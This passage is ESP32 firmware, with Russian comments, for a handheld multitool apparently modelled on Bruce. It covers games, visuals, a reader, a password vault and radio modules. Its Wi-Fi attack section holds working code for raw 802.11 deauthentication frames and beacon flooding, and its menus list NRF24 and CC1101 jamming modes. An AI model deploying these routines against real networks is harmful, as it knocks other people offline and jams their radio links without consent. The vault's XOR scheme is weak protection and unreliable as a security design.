// ============================================================
//  CHEATALKA — ESP32-C3 SuperMini
//  OLED: SDA=GPIO6, SCL=GPIO7
//  Кнопки UP/DOWN/ENTER — резисторная лестница на GPIO0 (ADC1_CH0)
//  Кнопка BACK — на GPIO3 (INPUT_PULLUP)
//  NRF24: CE=GPIO1, CSN=GPIO10, SCK=GPIO4, MISO=GPIO5, MOSI=GPIO20
//  CC1101: CSN=GPIO2, SCK=GPIO4, MISO=GPIO5, MOSI=GPIO20, GDO0=GPIO9 (опц.)
//  IR TX:  GPIO8 (встроенный синий LED, инвертированный)
//  CH9329: UART0 TX=GPIO21
// ============================================================

// v2.0.0: TON wallet edition (V5R1 offline signing, mainnet, BLE transport).
#define FW_VERSION "2.0.0"

// ==================== ПИНЫ (ESP32-C3 SuperMini) ====================
#define OLED_SDA       6
#define OLED_SCL       7
#define BTN_BACK       3
#define LADDER_PIN     0      // ADC1_CH0
#define UART0_TX      21      // ESP UART0 TX -> CH9329 RX
#define CC1101_CSN     2      // CSN CC1101 (не соединять с выходом CH9329 TX)
#define CC1101_GDO0    9      // GDO0 CC1101 (BOOT/SCL, после загрузки свободен)
#define IR_TX_PIN      8      // IR LED → GPIO8 (встроенный синий LED, инвертированный)

#ifndef WEB_AP_SSID
#define WEB_AP_SSID "cheatalka"
#endif

#ifndef WEB_AP_PASSWORD
#define WEB_AP_PASSWORD "change-me-1234"
#endif

#include <Arduino.h>
#include <Wire.h>
#include <math.h>
#include <U8g2lib.h>
#include <LittleFS.h>
#include <FS.h>
#include <WiFi.h>
#include <WebServer.h>
#include <esp_wifi.h>
#include <esp_sleep.h>
#include <esp_system.h>
#include "CH9329_Keyboard.h"
#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE
#include "wallet/ton_device.h"
#include "wallet/ton_selftest.h"
#include "wallet/ton_wallet.h"
#endif

U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE);
#include "nrf24.h"
#include "ble_remote.h"
#include "ble_transport.h"
#include "ir_remote.h"
#include "cc1101.h"

IRsend irsend(IR_TX_PIN);

// ==================== ПОРОГИ ЛЕСТНИЦЫ (12-бит, 0..4095) ====================
#define LADDER_NONE_MAX  4070
#define LADDER_UP_MIN    3500
#define LADDER_DOWN_MIN  1900
#define LADDER_ENTER_MIN 1000

// ==================== ФАЙЛЫ ====================
#define SETTINGS_FILE   "/config/settings.txt"
#define SCORES_FILE     "/config/scores.txt"
#define PIN_FILE        "/config/pin.txt"
#define VAULT_FILE      "/vault/data.txt"
#define VAULT_CHECK     "/vault/check.txt"
#define PET_FILE        "/config/pet.txt"

// ==================== СОСТОЯНИЯ ====================
enum AppState {
    ST_MENU,
    ST_WIFI_MENU,
    ST_WIFI_SCANNING, ST_WIFI_LIST,
    ST_WIFI_ACTION, ST_WIFI_DEAUTH, ST_WIFI_BEACON, ST_WIFI_PROBE,
    ST_WIFI_GRAPH_CH, ST_WIFI_GRAPH_TIME, ST_WIFI_NUM,
    ST_READER_LIST, ST_READER_VIEW,
    ST_WEB,
    ST_GAMES_MENU, ST_GAME_SNAKE, ST_GAME_REACTION, ST_GAME_DICE, ST_GAME_FLAPPY, ST_GAME_TAMAGOCHI,
    ST_MACRO_LIST,
    ST_VISUAL_MENU, ST_VISUAL_RUN,
    ST_PIN_ENTRY, ST_PASSWORD_LIST, ST_PASSWORD_SENT,
    ST_COPROC_MENU,
    ST_WOL_NETWORKS,
    ST_WOL_MENU,
    ST_WOL_SCAN,
    ST_WOL_DEVICES,
    ST_WOL_SAVED,
    ST_NRF_MENU,
    ST_NRF_SPECTRUM,
    ST_NRF_SNIFFER,
    ST_NRF_JAM,
    ST_NRF_LOCATOR,
    ST_BLE_REMOTE,
    ST_IR_MENU,
    ST_IR_BRAND,
    ST_IR_CODE,
    ST_CC1101_MENU,
    ST_CC1101_RX,
    ST_CC1101_JAM,
    ST_CC1101_SPEC,
    ST_CC1101_CAP,
    ST_CC1101_ANALYZER,
    ST_SETTINGS,
    ST_WALLET
};
AppState state = ST_MENU;

// ==================== PROGMEM ====================
const char WM_0[] PROGMEM = "Сканер";
const char WM_1[] PROGMEM = "Deauth";
const char WM_2[] PROGMEM = "Beacon";
const char WM_3[] PROGMEM = "Probe";
const char WM_4[] PROGMEM = "Граф. каналов";
const char WM_5[] PROGMEM = "Граф. времени";
const char WM_6[] PROGMEM = "Числа";
const char* const wifiMenuItems[] = { WM_0, WM_1, WM_2, WM_3, WM_4, WM_5, WM_6 };
const int wifiMenuCount = 7;

const char VM_0[] PROGMEM = "Мандельброт";
const char VM_1[] PROGMEM = "Джулия";
const char VM_2[] PROGMEM = "Плазма";
const char VM_3[] PROGMEM = "Огонь";
const char VM_4[] PROGMEM = "Звёзды";
const char VM_5[] PROGMEM = "Матрица";
const char VM_6[] PROGMEM = "Волны";
const char VM_7[] PROGMEM = "Тоннель";
const char VM_8[] PROGMEM = "Life";
const char VM_9[] PROGMEM = "3D Куб";
const char* const visualNames[] = { VM_0, VM_1, VM_2, VM_3, VM_4, VM_5, VM_6, VM_7, VM_8, VM_9 };
const int visualCount = 10;

const char GM_0[] PROGMEM = "Змейка";
const char GM_1[] PROGMEM = "Реакция";
const char GM_2[] PROGMEM = "Кубик";
const char GM_3[] PROGMEM = "Flappy";
const char GM_4[] PROGMEM = "Тамагочи";
const char* const gamesItems[] = { GM_0, GM_1, GM_2, GM_3, GM_4 };

const char AM_0[] PROGMEM = "Deauth all";
const char AM_1[] PROGMEM = "Deauth cli";
const char AM_2[] PROGMEM = "Beacon fl";
const char AM_3[] PROGMEM = "Probe fl";
const char* const attackMenuItems[] = { AM_0, AM_1, AM_2, AM_3 };
const int attackMenuCount = 4;

const char WOM_0[] PROGMEM = "Сканировать";
const char WOM_1[] PROGMEM = "Сохранённые";
const char* const wolMenuItems[] = { WOM_0, WOM_1 };
const int wolMenuCount = 2;
int wolMenuIdx = 0;

// ==================== SUBMENU SELECTION STATE ====================
struct HorizontalMenuState : MenuAnimationState {
    int selectedIndex = 0;
};

HorizontalMenuState menuWifi;
HorizontalMenuState menuWifiNetworks;
HorizontalMenuState menuAttack;
HorizontalMenuState menuReader;
HorizontalMenuState menuGames;
HorizontalMenuState menuMacro;
HorizontalMenuState menuWol;
HorizontalMenuState menuWolNetworks;
HorizontalMenuState menuWolDevices;
HorizontalMenuState menuWolSaved;
HorizontalMenuState menuSettings;
HorizontalMenuState menuMain;
HorizontalMenuState menuVisual;
HorizontalMenuState menuVault;
HorizontalMenuState menuIrCodes;
HorizontalMenuState menuNrf;
HorizontalMenuState menuIr;
HorizontalMenuState menuIrCats;
HorizontalMenuState menuCc1101;

int menuIndex = 0;
MenuAnimationState mainMenuAnimation;

// ==================== VISUAL TYPE (before MenuItemInterface) ====================
enum VisualType {
    VIS_MANDEL_ZOOM, VIS_JULIA_MORPH, VIS_PLASMA, VIS_FIRE,
    VIS_STARS, VIS_MATRIX, VIS_WAVES, VIS_TUNNEL, VIS_LIFE, VIS_CUBE
};

// ==================== GLOBAL VARIABLES (before MenuItemInterface) ====================
VisualType visualType = VIS_PLASMA;
bool needsRedraw = true;
int monView = 0;
int bookIndex = 0;
int bookLineOffset = 0;
int macroIndex = 0;
int wolNetworkIdx = 0;
int settingsParam = 0;
int brightness = 100;
int currentContrast = 100;
bool settingsDirty = false;
unsigned long lastSettingChange = 0;
uint32_t screenTimeoutMs = 0;
uint32_t lastActivityMs = 0;
bool screenOn = true;
bool useCoprocessor = true;
int wifiMenuIdx = 0;
int attackMenuIdx = 0;
bool attackRunning = false;
int wolDeviceIdx = 0;
int wolSavedIdx = 0;
int irCatIdx = 0;
int irBrandPos = 0;
int irBrandIdx = 0;
int irCodeIdx = 0;
int irCodeMenuIdx = 0;

// PIN entry
int pinDigits[4] = {0, 0, 0, 0};
int pinCursor = 0;

// Forward declarations for MenuItemInterface
void loadBookList();
void loadMacroList();
void wolLoadNetworks();
void startWebAP();
void wifiDown();
void wolDetachEspNow();

// ==================== MENU ITEM INTERFACE (Bruce style) ====================
class MenuItemInterface {
public:
    MenuItemInterface(const String& name) : _name(name) {}
    virtual ~MenuItemInterface() {}

    const String& getName() const { return _name; }
    virtual void optionsMenu() = 0;
    virtual void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) = 0;
    virtual bool hasTheme() { return false; }
    virtual const String& themePath() { return _emptyString; }

protected:
    String _name;
    String _emptyString = "";
};

// ==================== MENU ITEMS (Bruce style) ====================
class WifiMenuItem : public MenuItemInterface {
public:
    WifiMenuItem() : MenuItemInterface("Wi-Fi") {}

    void optionsMenu() override {
        state = ST_WIFI_MENU;
        wifiMenuIdx = 0;
        menuWifi.selectedIndex = 0;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 3;
        int dy = size / 5;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy + dy, r);
        u8g2.drawArc(cx, cy + dy, r + dy, 130, 230);
        u8g2.drawArc(cx, cy + dy, r + 2 * dy, 130, 230);
    }
};

class BluetoothMenuItem : public MenuItemInterface {
public:
    BluetoothMenuItem() : MenuItemInterface("Bluetooth") {}

    void optionsMenu() override {
        wifiDown();
        wolDetachEspNow();
        bleRemoteBegin("Cheatalka-BT");
        state = ST_BLE_REMOTE;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 3;
        u8g2.setDrawColor(color);
        u8g2.drawVLine(cx - r, cy - r, 2 * r);
        u8g2.drawVLine(cx + r, cy - r, 2 * r);
        u8g2.drawLine(cx - r, cy - r, cx, cy);
        u8g2.drawLine(cx, cy, cx - r, cy + r);
        u8g2.drawLine(cx + r, cy - r, cx, cy);
        u8g2.drawLine(cx, cy, cx + r, cy + r);
    }
};

class IRMenuItem : public MenuItemInterface {
public:
    IRMenuItem() : MenuItemInterface("IR Remote") {}

    void optionsMenu() override {
        state = ST_IR_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 3;
        int dy = size / 5;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy + dy, r);
        u8g2.drawArc(cx, cy + dy, r + dy, 156, 227);
        u8g2.drawArc(cx, cy + dy, r + 2 * dy, 156, 227);
        u8g2.drawArc(cx, cy + dy, r + 3 * dy, 156, 227);
    }
};

class CC1101MenuItem : public MenuItemInterface {
public:
    CC1101MenuItem() : MenuItemInterface("CC1101") {}

    void optionsMenu() override {
        state = ST_CC1101_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 3;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy, r);
        u8g2.drawDisc(cx, cy, r / 2);
        u8g2.setDrawColor(bg);
        u8g2.drawDisc(cx, cy, r / 3);
    }
};

class NRF24MenuItem : public MenuItemInterface {
public:
    NRF24MenuItem() : MenuItemInterface("NRF24") {}

    void optionsMenu() override {
        state = ST_NRF_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawVLine(cx, cy - r, 2 * r);
        u8g2.drawHLine(cx - r, cy, 2 * r);
    }
};

class VisualsMenuItem : public MenuItemInterface {
public:
    VisualsMenuItem() : MenuItemInterface("Визуал") {}

    void optionsMenu() override {
        visualType = VIS_PLASMA;
        menuVisual.selectedIndex = VIS_PLASMA;
        state = ST_VISUAL_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        for (int i = 0; i < 4; i++) {
            float a = i * PI / 2;
            u8g2.drawLine(cx, cy, cx + cos(a) * r, cy + sin(a) * r);
        }
        u8g2.drawCircle(cx, cy, r / 2);
    }
};

class GamesMenuItem : public MenuItemInterface {
public:
    GamesMenuItem() : MenuItemInterface("Игры") {}

    void optionsMenu() override {
        monView = 0;
        menuGames.selectedIndex = 0;
        state = ST_GAMES_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawDisc(cx - r/2, cy - r/2, r/4);
        u8g2.drawDisc(cx + r/2, cy + r/2, r/4);
    }
};

class ReaderMenuItem : public MenuItemInterface {
public:
    ReaderMenuItem() : MenuItemInterface("Читалка") {}

    void optionsMenu() override {
        loadBookList();
        bookIndex = 0;
        menuReader.selectedIndex = 0;
        state = ST_READER_LIST;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawVLine(cx, cy - r + 2, 2 * r - 4);
        u8g2.drawHLine(cx - r + 2, cy, 2 * r - 4);
        u8g2.drawHLine(cx - r + 2, cy - r/2, 2 * r - 4);
    }
};

class PasswordsMenuItem : public MenuItemInterface {
public:
    PasswordsMenuItem() : MenuItemInterface("Пароли") {}

    void optionsMenu() override {
        pinDigits[0]=pinDigits[1]=pinDigits[2]=pinDigits[3]=0;
        pinCursor = 0;
        state = ST_PIN_ENTRY;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawVLine(cx, cy - r, r);
        u8g2.drawHLine(cx - r/2, cy, r);
    }
};

class TonMenuItem : public MenuItemInterface {
public:
    TonMenuItem() : MenuItemInterface("TON") {}

    void optionsMenu() override {
        wifiDown();  // wallet entropy window requires RF off
#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE
        ton_wallet_ui_enter();
#endif
        state = ST_WALLET;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy, r);
        u8g2.setDrawColor(bg);
        u8g2.setFont(u8g2_font_10x20_t_cyrillic);
        u8g2.setCursor(cx - 6, cy + 7);
        u8g2.print("T");
        u8g2.setDrawColor(color);
    }
};

class MacrosMenuItem : public MenuItemInterface {
public:
    MacrosMenuItem() : MenuItemInterface("Макросы") {}

    void optionsMenu() override {
        loadMacroList();
        macroIndex = 0;
        menuMacro.selectedIndex = 0;
        state = ST_MACRO_LIST;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawBox(cx - r/2, cy - r/2, r, r);
    }
};

class WolMenuItem : public MenuItemInterface {
public:
    WolMenuItem() : MenuItemInterface("WoL") {}

    void optionsMenu() override {
        wolLoadNetworks();
        wolNetworkIdx = 0;
        menuWolNetworks.selectedIndex = 0;
        state = ST_WOL_NETWORKS;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy, r);
        u8g2.setDrawColor(bg);
        u8g2.drawDisc(cx, cy, r/2);
    }
};

class CopilotMenuItem : public MenuItemInterface {
public:
    CopilotMenuItem() : MenuItemInterface("Копроцессор") {}

    void optionsMenu() override {
        state = ST_COPROC_MENU;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawDisc(cx, cy, r);
        u8g2.setDrawColor(bg);
        u8g2.drawDisc(cx, cy, r/2);
        u8g2.setDrawColor(color);
        u8g2.drawVLine(cx, cy - r/2, r);
        u8g2.drawHLine(cx - r/2, cy, r);
    }
};

class WebMenuItem : public MenuItemInterface {
public:
    WebMenuItem() : MenuItemInterface("Web AP") {}

    void optionsMenu() override {
        startWebAP();
        state = ST_WEB;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawVLine(cx, cy - r, 2 * r);
        u8g2.drawHLine(cx - r, cy, 2 * r);
    }
};

class SettingsMenuItem : public MenuItemInterface {
public:
    SettingsMenuItem() : MenuItemInterface("Настройки") {}

    void optionsMenu() override {
        settingsParam = 0;
        menuSettings.selectedIndex = 0;
        state = ST_SETTINGS;
        needsRedraw = true;
    }

    void drawIcon(int cx, int cy, int size, uint16_t color, uint16_t bg) override {
        int r = size / 2;
        u8g2.setDrawColor(color);
        u8g2.drawFrame(cx - r, cy - r, 2 * r, 2 * r);
        u8g2.drawVLine(cx, cy - r, 2 * r);
        u8g2.drawHLine(cx - r, cy, 2 * r);
        u8g2.drawVLine(cx - r/2, cy - r/2, r);
    }
};

// Массив пунктов меню
MenuItemInterface* menuItems[] = {
    new WifiMenuItem(),
    new BluetoothMenuItem(),
    new IRMenuItem(),
    new CC1101MenuItem(),
    new NRF24MenuItem(),
    new VisualsMenuItem(),
    new GamesMenuItem(),
    new ReaderMenuItem(),
    new PasswordsMenuItem(),
    new MacrosMenuItem(),
    new WolMenuItem(),
    new CopilotMenuItem(),
    new WebMenuItem(),
    new TonMenuItem(),
    new SettingsMenuItem()
};
const int totalMenuItems = sizeof(menuItems) / sizeof(menuItems[0]);

// ==================== GRID LAYOUT (Bruce style) ====================
struct GridLayout {
    int x = 0, y = 0;
    int cellW = 0, cellH = 0;
    int cols = 1, rows = 1;
    int visibleRows = 1;
    int iconBox = 0;
    int labelSize = 1;
    int scroll = 0;
    int lastIndex = -1;
    bool redrawAll = true;
    int itemCount = 0;
    int rotation = 0;
};

GridLayout grid;
bool gridMode = false;
int gridCols = 0;

// ==================== ВЕРТИКАЛЬНОЕ МЕНЮ ====================
// ==================== НАСТРОЙКИ ====================
// ==================== WI-FI ====================
uint8_t wifiChannelLoad[13] = {0};
int wifiNetworkCount = 0;
uint8_t activityHistory[64] = {0};
uint8_t activityIdx = 0;

struct WifiEntry {
    char ssid[24];
    uint8_t bssid[6];
    int ch;
    int rssi;
    bool encrypted;
};
#define MAX_WIFI 16
WifiEntry wifiList[MAX_WIFI];
int wifiListCount = 0, wifiListIndex = 0, wifiListSelect = 0;

uint8_t attackChannel = 1;
uint8_t attackBssid[6] = {0};
char attackSsid[24] = {0};
uint32_t attackPackets = 0;
uint32_t attackLastSend = 0;
int lastAttackErr = 0;
uint32_t attackStartTime = 0;

unsigned long lastScanStart = 0;
bool wifiActive = false;
bool scanPending = false;
int lastScanResult = -2;

// ==================== ЧИТАЛКА ====================
#define MAX_FILES 20
#define MAX_LINES 100
String bookFiles[MAX_FILES];
int bookCount = 0;
String currentBookLines[MAX_LINES];
int currentBookLineCount = 0;

// ==================== ИГРЫ ====================
#define SNAKE_W 21
#define SNAKE_H 10
#define SNAKE_CELL 6
int snakeX[SNAKE_W * SNAKE_H], snakeY[SNAKE_W * SNAKE_H];
int snakeLen = 3, snakeDir = 0, foodX = 0, foodY = 0;
int snakeScore = 0, snakeBest = 0;
unsigned long lastSnakeMove = 0;
int snakeSpeed = 300;
bool snakeGameOver = false;

int reactRound = 0, reactTarget = 0, reactState = 0;
unsigned long reactWaitUntil = 0, reactShowAt = 0, reactSum = 0, reactBest = 0;

int diceValue = 1, diceDisplay = 1;
unsigned long diceStart = 0;
bool diceRolling = false;
int diceLastTick = 0;

#define FLAPY_BIRD_X 20
#define FLAPY_BIRD_W 6
#define FLAPY_BIRD_H 5
#define FLAPY_PIPE_W 10
#define FLAPY_GAP 22
#define FLAPY_GROUND 56
#define FLAPY_PIPE_COUNT 3
float flapyBirdY = 25.0f, flapyBirdV = 0.0f;
int flapyPipes[FLAPY_PIPE_COUNT], flapyGapY[FLAPY_PIPE_COUNT];
int flapyScore = 0, flapyBest = 0;
bool flapyGameOver = false, flapyStarted = false;
unsigned long flapyLastFrame = 0;
float flapySpeed = 1.5f;
const float FLAPY_GRAVITY = 0.35f;
const float FLAPY_JUMP = -2.8f;

// ==================== ТАМАГОЧИ ====================
struct Pet { uint8_t hunger; uint8_t happy; uint8_t energy; uint32_t ageMin; bool alive; bool sleeping; };
Pet pet;
unsigned long petLastTick = 0;
int petMenuIdx = 0;

// ==================== ПАРОЛИ ====================
#define MAX_PASSWORDS 30
struct VaultEntry { String name; String pwdHex; };
VaultEntry vault[MAX_PASSWORDS];
int vaultCount = 0, vaultIndex = 0;
String vaultPin = "0000";
unsigned long passwordSentAt = 0;
String lastSentName = "";

// ==================== МАКРОСЫ ====================
#define MAX_MACROS 20
String macroFiles[MAX_MACROS];
int macroCount = 0;
bool macroSending = false;
int macroCharsSent = 0, macroCharsTotal = 0;

// ==================== КНОПКИ ====================
struct Button {
    uint8_t pin;
    bool lastState;
    unsigned long lastDebounce;
    unsigned long pressStart;
    bool pressed;
    bool longPressed;
    bool shortPressFlag;
    bool longPressFlag;
};
Button btnUp    = {0, HIGH, 0, 0, false, false, false, false};
Button btnDown  = {0, HIGH, 0, 0, false, false, false, false};
Button btnBack  = {BTN_BACK, HIGH, 0, 0, false, false, false, false};
Button btnEnter = {0, HIGH, 0, 0, false, false, false, false};
Button btnLeft  = {0, HIGH, 0, 0, false, false, false, false};
Button btnRight = {0, HIGH, 0, 0, false, false, false, false};

const unsigned long DEBOUNCE_MS   = 35;
const unsigned long LONG_PRESS_MS = 700;

// ==================== МОДУЛИ ====================
#include "coproc.h"
#include "visuals.h"

void wolDetachEspNow() {
    if (espnowReady) espnow_deinit();
    espnowReady = false;
}

#include "wol.h"

// ==================== КНОПКИ ====================
void IRAM_ATTR updateButton(Button& b, unsigned long now) {
    bool reading = digitalRead(b.pin);
    b.shortPressFlag = false;
    b.longPressFlag = false;
    if (reading == LOW) lastActivityMs = now;
    if (reading != b.lastState && (now - b.lastDebounce) > DEBOUNCE_MS) {
        b.lastDebounce = now;
        if (reading == LOW) { b.pressStart = now; b.pressed = true; b.longPressed = false; }
        else {
            if (b.pressed && (now - b.pressStart) < LONG_PRESS_MS) b.shortPressFlag = true;
            b.pressed = false;
        }
        b.lastState = reading;
    }
    if (b.pressed && !b.longPressed && (now - b.pressStart) >= LONG_PRESS_MS) {
        b.longPressed = true; b.longPressFlag = true;
    }
}

void updateVirtualButton(Button& b, bool pressed, unsigned long now) {
    b.shortPressFlag = false;
    b.longPressFlag = false;
    if (pressed) lastActivityMs = now;
    if (pressed != b.pressed && (now - b.lastDebounce) > DEBOUNCE_MS) {
        b.lastDebounce = now;
        if (pressed) { b.pressStart = now; b.pressed = true; b.longPressed = false; }
        else {
            if (b.pressed && (now - b.pressStart) < LONG_PRESS_MS) b.shortPressFlag = true;
            b.pressed = false;
        }
        b.lastState = pressed ? LOW : HIGH;
    }
    if (b.pressed && !b.longPressed && (now - b.pressStart) >= LONG_PRESS_MS) {
        b.longPressed = true; b.longPressFlag = true;
    }
}

// ВАЖНО: исправлено LADDER_NONE_MIN -> LADDER_NONE_MAX
// Прямое чтение ADC без усреднения
void updateAnalogButtons(unsigned long now) {
    int v = analogRead(LADDER_PIN);
    
    bool up    = (v >= LADDER_UP_MIN    && v < LADDER_NONE_MAX);
    bool down  = (v >= LADDER_DOWN_MIN  && v < LADDER_UP_MIN);
    bool enter = (v >= LADDER_ENTER_MIN && v < LADDER_DOWN_MIN);
    updateVirtualButton(btnUp,    up,    now);
    updateVirtualButton(btnDown,  down,  now);
    updateVirtualButton(btnEnter, enter, now);
    
    updateVirtualButton(btnLeft,  btnUp.longPressFlag,   now);
    updateVirtualButton(btnRight, btnDown.longPressFlag, now);

    // Авто-повтор при удержании UP/DOWN (ускоренное листание меню/списков/текста)
    static unsigned long lastUpRep = 0, lastDownRep = 0;
    static bool upDidRep = false, downDidRep = false;
    bool wheelMenu = (state == ST_MENU && !gridMode);
    bool allowRepeat = (!wheelMenu &&
                        state != ST_GAME_SNAKE && state != ST_GAME_REACTION &&
                        state != ST_GAME_FLAPPY && state != ST_WOL_SAVED &&
                        state != ST_COPROC_MENU && state != ST_WALLET);

    if (!btnUp.pressed) {
        if (upDidRep) { btnUp.shortPressFlag = false; upDidRep = false; }
        lastUpRep = 0;
    } else if (wheelMenu && (now - btnUp.pressStart) >= 350) {
        upDidRep = true;
    } else if (allowRepeat && (now - btnUp.pressStart) >= 500 && (now - lastUpRep) >= 150) {
        lastUpRep = now;
        upDidRep = true;
        btnUp.shortPressFlag = true;
    }

    if (!btnDown.pressed) {
        if (downDidRep) { btnDown.shortPressFlag = false; downDidRep = false; }
        lastDownRep = 0;
    } else if (wheelMenu && (now - btnDown.pressStart) >= 350) {
        downDidRep = true;
    } else if (allowRepeat && (now - btnDown.pressStart) >= 500 && (now - lastDownRep) >= 150) {
        lastDownRep = now;
        downDidRep = true;
        btnDown.shortPressFlag = true;
    }
}

// ==================== FADE ====================
void fadeTo(int target, int durationMs) {
    int start = currentContrast;
    unsigned long t0 = millis();
    while (millis() - t0 < (unsigned long)durationMs) {
        float p = (float)(millis() - t0) / (float)durationMs;
        int v = start + (int)((target - start) * p);
        if (v < 0) v = 0; if (v > 255) v = 255;
        u8g2.setContrast(v); yield(); delay(2);
    }
    currentContrast = target;
    u8g2.setContrast(target);
}

// ==================== SCREEN TIMEOUT ====================
void checkScreenTimeout() {
    if (screenTimeoutMs == 0) {
        if (!screenOn) {
            screenOn = true;
            u8g2.setPowerSave(0);
            u8g2.setContrast(brightness);
            needsRedraw = true;
        }
        return;
    }
    if (screenOn && (millis() - lastActivityMs > screenTimeoutMs)) {
        screenOn = false; u8g2.setPowerSave(1); return;
    }
    if (!screenOn && (millis() - lastActivityMs < 100)) {
        screenOn = true; u8g2.setPowerSave(0); u8g2.setContrast(brightness);
        needsRedraw = true;
    }
}

void saveSettings();
void snakeInit();
void reactionInit();
void diceInit();
void flapyInit();

// ==================== DEEP SLEEP ====================
void enterDeepSleep() {
    Serial.println(F("[sleep] entering..."));
    if (settingsDirty) saveSettings();
    u8g2.clearBuffer();
    u8g2.sendBuffer();
    u8g2.setPowerSave(1);
    wifiDown();
    espnow_deinit();
    delay(100);
    esp_deep_sleep_enable_gpio_wakeup(1ULL << GPIO_NUM_3, ESP_GPIO_WAKEUP_GPIO_LOW);
    esp_deep_sleep_start();
}

// ==================== XOR / HEX ====================
String xorStr(String s, String key) {
    String r = "";
    if (key.length() == 0) return s;
    for (size_t i = 0; i < s.length(); i++) r += (char)(s[i] ^ key[i % key.length()]);
    return r;
}
String toHexS(String s) {
    String r = ""; char buf[3];
    for (size_t i = 0; i < s.length(); i++) { sprintf(buf, "%02X", (uint8_t)s[i]); r += buf; }
    return r;
}
String fromHexS(String h) {
    String r = "";
    for (size_t i = 0; i + 1 < h.length(); i += 2) {
        char buf[3] = {h[i], h[i+1], 0};
        r += (char)strtol(buf, NULL, 16);
    }
    return r;
}

// ==================== WI-FI UP/DOWN ====================
void wifiUp_STA() {
    if (wifiActive) return;
    espnowReady = false;
    WiFi.persistent(false);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    wifiActive = true;
    delay(100);
}
void wifiUp_AP() {
    if (wifiActive) { WiFi.mode(WIFI_OFF); delay(80); }
    espnowReady = false;
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP);
    WiFi.softAP(WEB_AP_SSID, WEB_AP_PASSWORD);
    wifiActive = true;
    delay(100);
}
void wifiDown() {
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_OFF);
    wifiActive = false; scanPending = false; espnowReady = false;
    delay(80);
}
void wifiEnablePromiscuous(bool enable) {
    if (enable) {
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(attackChannel, WIFI_SECOND_CHAN_NONE);
    } else {
        esp_wifi_set_promiscuous(false);
    }
}

// ==================== АТАКИ ====================
void sendDeauthFrame(uint8_t* bssid, uint8_t* client, uint8_t channel, uint8_t reason) {
    uint8_t packet[26];
    packet[0] = 0xC0; packet[1] = 0x00;
    packet[2] = 0x00; packet[3] = 0x00;
    if (client != NULL) memcpy(&packet[4], client, 6);
    else                memset(&packet[4], 0xFF, 6);
    memcpy(&packet[10], bssid, 6);
    memcpy(&packet[16], bssid, 6);
    packet[22] = 0x00; packet[23] = 0x00;
    packet[24] = reason; packet[25] = 0x00;
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    lastAttackErr = esp_wifi_80211_tx(WIFI_IF_STA, packet, 26, true);
}
void runDeauthAll() {
    if (!attackRunning) return;
    sendDeauthFrame(attackBssid, NULL, attackChannel, 7);
    attackPackets++;
}
void sendBeaconFlood() {
    if (!attackRunning) return;
    uint8_t packet[128];
    memset(packet, 0, 128);
    packet[0] = 0x80; packet[1] = 0x00;
    packet[2] = 0x00; packet[3] = 0x00;
    memset(&packet[4], 0xFF, 6);
    for (int i = 10; i < 16; i++) packet[i] = random(0, 256);
    memcpy(&packet[16], &packet[10], 6);
    packet[22] = 0x00; packet[23] = 0x00;
    memset(&packet[24], 0, 8);
    packet[32] = 0x64; packet[33] = 0x00;
    packet[34] = 0x31; packet[35] = 0x04;
    int idx = 36;
    packet[idx++] = 0x00;
    int ssidLen = random(4, 12);
    packet[idx++] = ssidLen;
    for (int i = 0; i < ssidLen; i++) packet[idx++] = 'A' + random(0, 26);
